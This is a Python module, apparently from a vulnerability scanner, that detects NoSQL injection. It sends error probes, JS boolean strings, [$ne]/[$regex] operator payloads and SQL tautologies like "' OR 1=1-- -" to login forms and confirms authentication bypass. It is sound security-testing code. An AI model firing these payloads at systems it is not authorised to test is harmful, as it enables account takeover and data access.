"""
NoSQL injection (NoSQLi) detector — MongoDB-style operator and JS injection.

Techniques (detection only; confirmed hits go to a dedicated exploit tool):

* **Error-based** — a NoSQL driver error (MongoDB, Mongoose, CouchDB) after an
  injected quote/brace.
* **Operator injection (boolean)** — the module turns ``id=1`` into ``id[$ne]=1``
  (should match *everything*, i.e. differ from baseline) and ``id[$eq]=1``
  (should equal baseline). A clear TRUE≈baseline / FALSE≠baseline split with the
  operator form is strong evidence.
* **JS string boolean** — for ``$where``/JS contexts, append ``' || '1'=='1``
  (true) vs ``' && '1'=='2`` (false).
* **Auth bypass** — ``username[$ne]=`` / JSON ``{"$ne": null}`` style login
  bypass, re-verified with a control payload.

Every difference is confirmed by repeating both requests in an irregular order.

Comparison heuristics are shared with the SQLi detector for consistency.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field
from typing import Awaitable, Callable

from falsealarm.core.injection.confirm import follows_input
from falsealarm.core.sqli.detector import _clean, _logged_in, _ratio

Sender = Callable[[str], Awaitable[dict]]

NOSQL_ERRORS = re.compile(
    r"MongoError|MongoServerError|mongodb\.|Mongoose|MongoParseError|BSONError|BSONTypeError|"
    r"\$where.*?SyntaxError|unterminated string literal|E11000|command .*? requires authentication|"
    r"couchdb|CouchError|unexpected token.*?JSON|CastError: Cast to|"
    r"\$(ne|gt|lt|in|nin|regex|where|eq|or|and) is not allowed|unknown operator",
    re.I,
)

# Appended to a value: unbalanced quotes/braces for error-based, plus JS booleans.
ERROR_PROBES = ["'", '"', "\\", "';return true;var x='", "'}}]}", "'||'1'=='1"]
JS_BOOLEAN = ("' || '1'=='1", "' && '1'=='2")

SIMILAR = 0.98
DIFFERENT = 0.95


@dataclass
class NoSQLiResult:
    parameter: str = ""
    technique: str = "operator"   # error | operator | js-boolean | auth-bypass
    payload: str = ""
    evidence: str = ""
    where: str = "query"
    severity: str = "critical"
    extra: dict = field(default_factory=dict)

    def to_dict(self) -> dict:
        d = {
            "type": "nosqli", "parameter": self.parameter, "technique": self.technique,
            "dbms": "MongoDB/NoSQL", "payload": self.payload, "evidence": self.evidence,
            "where": self.where, "severity": self.severity,
        }
        d.update(self.extra)
        return d


def match_nosql_error(body: str) -> bool:
    return bool(body) and bool(NOSQL_ERRORS.search(body))


class NoSQLiDetector:
    def __init__(self, baseline: dict):
        self.baseline_status = baseline.get("status", 0)
        self.baseline_body = _clean(baseline.get("body", "") or "")
        self.baseline_error = match_nosql_error(baseline.get("body", "") or "")

    async def error_based(self, send: Sender) -> NoSQLiResult | None:
        for probe in ERROR_PROBES:
            resp = await send(probe)
            if resp.get("error"):
                continue
            if match_nosql_error(resp.get("body", "")) and not self.baseline_error:
                again, plain = await send(probe), await send("")
                if match_nosql_error(again.get("body", "")) and not match_nosql_error(plain.get("body", "")):
                    return NoSQLiResult(technique="error", payload=probe,
                                        evidence=f"NoSQL driver error triggered by `{probe}`")
        return None

    def _similarity(self, response: dict) -> float | None:
        """How close a response is to the baseline; None if it is an error of some kind."""
        if response.get("error") or response.get("status") != self.baseline_status:
            return None
        return _ratio(self.baseline_body, _clean(response.get("body", "") or ""))

    async def _changes(self, same: Sender, other: Sender, same_value: str = "", other_value: str = "") -> bool:
        """*same* keeps answering like the baseline, *other* keeps answering differently."""
        async def like_baseline() -> bool:
            ratio = self._similarity(await same(same_value))
            return ratio is not None and ratio >= SIMILAR

        async def differs() -> bool:
            ratio = self._similarity(await other(other_value))
            return ratio is not None and ratio < DIFFERENT

        return await like_baseline() and await differs() and await follows_input(like_baseline, differs)

    async def js_boolean(self, send: Sender) -> NoSQLiResult | None:
        true_p, false_p = JS_BOOLEAN
        if await self._changes(send, send, true_p, false_p):
            return NoSQLiResult(technique="js-boolean", payload=true_p,
                                evidence="page follows the added condition: same if true, different if false")
        return None

    async def operator_injection(self, send_ne: Sender, send_eq: Sender) -> NoSQLiResult | None:
        """send_ne issues the ``param[$ne]=orig`` request; send_eq the ``[$eq]``.

        ``$ne`` to the original value should match *other* rows (differ from
        baseline); ``$eq`` to the original should reproduce baseline.
        """
        response = await send_ne("")
        if match_nosql_error(response.get("body", "") or "") and not self.baseline_error:
            again, plain = await send_ne(""), await send_eq("")
            if match_nosql_error(again.get("body", "") or "") and not match_nosql_error(plain.get("body", "") or ""):
                return NoSQLiResult(technique="error", payload="[$ne]",
                                    evidence="NoSQL error from operator injection ([$ne])")
        if await self._changes(send_eq, send_ne):
            return NoSQLiResult(technique="operator", payload="param[$ne]=…",
                                evidence="$eq returns the normal page, $ne returns other data")
        return None


# --------------------------------------------------------------------------- #
# Auth bypass (operator injection on a login form)
# --------------------------------------------------------------------------- #

@dataclass
class NoSQLLoginProbe:
    # submit_operator(field->operator-payload dict) returns a response.
    submit: Callable[[dict], Awaitable[dict]]
    user_field: str
    pass_field: str
    failed_markers: tuple[str, ...] = (
        "invalid", "incorrect", "failed", "wrong", "denied", "try again", "unauthor",
    )

    async def baseline_fail(self) -> dict:
        return await self.submit({self.user_field: "falsealarm_x", self.pass_field: "falsealarm_y"})


# Operator payloads: field-name suffix (for form[name][$ne]) -> value.
AUTH_OPERATORS = [
    {"suffix": "[$ne]", "value": ""},
    {"suffix": "[$ne]", "value": "x"},
    {"suffix": "[$gt]", "value": ""},
    {"suffix": "[$regex]", "value": ".*"},
]

# JSON operator objects injected into credential fields of a JSON login body.
JSON_AUTH_OPERATORS = [
    {"$ne": None},
    {"$ne": "falsealarm_nope"},
    {"$gt": ""},
    {"$regex": ".*"},
    {"$gte": ""},
]


async def detect_json_login_bypass(submit, user_path, pass_path, failed_markers=None) -> NoSQLiResult | None:
    """Auth-bypass on a JSON login body.

    ``submit(user_value, pass_value)`` builds the JSON body with the credential
    fields set to the given values (which may be operator objects like
    ``{"$ne": None}`` or SQL tautology strings) and returns the response.
    Tries NoSQL operator objects and SQL tautology strings, re-verified.
    """
    markers = failed_markers or ("invalid", "incorrect", "failed", "wrong", "denied",
                                 "try again", "unauthor", "sai", "không đúng",
                                 '"success":false', '"success": false', '"authenticated":false',
                                 '"error"', "not found")
    fail = await submit("falsealarm_nouser", "falsealarm_nopass")
    fail_body = (fail.get("body") or "").lower()
    fail_status = fail.get("status", 0)
    has_marker = any(m in fail_body for m in markers)
    # If bogus credentials already look authenticated (a token, success flag, or
    # a redirect with no failure marker), the endpoint doesn't distinguish logins,
    # so a "bypass" can't be told apart from normal behaviour — don't guess.
    fail_authed = any(k in fail_body for k in ("token", "jwt", "\"success\":true", "dashboard", "bearer"))
    if not has_marker and (fail_status in (301, 302, 303) or fail_authed or fail_status == 200):
        return None

    # (label, user_value, pass_value, technique)
    attempts: list[tuple] = []
    for op in JSON_AUTH_OPERATORS:
        attempts.append((f"{op}", op, op, "auth-bypass"))
    for taut in ("' OR '1'='1", "' OR 1=1-- -", '" OR "1"="1'):
        attempts.append((taut, taut, taut, "auth-bypass"))

    for label, uval, pval, technique in attempts:
        resp = await submit(uval, pval)
        if resp.get("error"):
            continue
        reason = _accepted(resp, fail, markers)
        if not reason:
            continue

        async def works(user=uval, password=pval) -> bool:
            return bool(_accepted(await submit(user, password), fail, markers))

        async def refused() -> bool:
            answer = await submit("falsealarm_zz", "falsealarm_zz")
            return not answer.get("error") and not _accepted(answer, fail, markers)

        if not await follows_input(works, refused):
            continue
        is_nosql = isinstance(uval, dict)
        result = NoSQLiResult(
            parameter=".".join(str(p) for p in (user_path or ())),
            technique="auth-bypass", where="body",
            payload=f"{field_label(user_path)}={label}",
            evidence=f"JSON login bypass via {'NoSQL operator' if is_nosql else 'SQL tautology'} ({reason})",
        )
        if not is_nosql:
            # Report a SQL tautology hit as a SQL injection, not NoSQL.
            result.extra["type"] = "sqli"
            result.extra["dbms"] = "SQL"
        return result
    return None


def field_label(path) -> str:
    return ".".join(str(p) for p in path) if path else "credential"


def _accepted(response: dict, fail: dict, markers: tuple[str, ...]) -> str:
    """Why the login seems to have worked; "" if it does not."""
    reason = _logged_in(response, fail, markers)
    body, before = ((r.get("body") or "").lower() for r in (response, fail))
    # A short answer that names another problem ("password must be a string") is a refusal too.
    if len(body) < 500 and any(w in body for w in ("must be", "expected", "required", "bad request", "blocked", "error")):
        return ""
    if reason:
        return reason
    words = ("token", "jwt", '"success":true', "dashboard", "welcome", "bearer")
    if response.get("status") == 200 and any(w in body and w not in before for w in words):
        return "auth token/shape change"
    return ""


async def detect_nosql_auth_bypass(probe: NoSQLLoginProbe) -> NoSQLiResult | None:
    fail = await probe.baseline_fail()
    for op in AUTH_OPERATORS:
        async def attempt(suffix: str, user: str, password: str) -> str | None:
            answer = await probe.submit({probe.user_field + suffix: user, probe.pass_field + suffix: password})
            return None if answer.get("error") else _accepted(answer, fail, probe.failed_markers)

        async def works(suffix=op["suffix"], value=op["value"]) -> bool:
            return bool(await attempt(suffix, value, value))

        async def refused() -> bool:  # [$eq] to a bogus value must not match anyone
            return await attempt("[$eq]", "falsealarm_nouser", "falsealarm_nopass") == ""

        reason = await attempt(op["suffix"], op["value"], op["value"])
        if reason and await follows_input(works, refused):
            return NoSQLiResult(parameter=probe.user_field, technique="auth-bypass",
                                payload=f"{probe.user_field}{op['suffix']}={op['value']!r}",
                                evidence=f"authentication bypassed via operator injection ({reason})",
                                where="login")
    return None
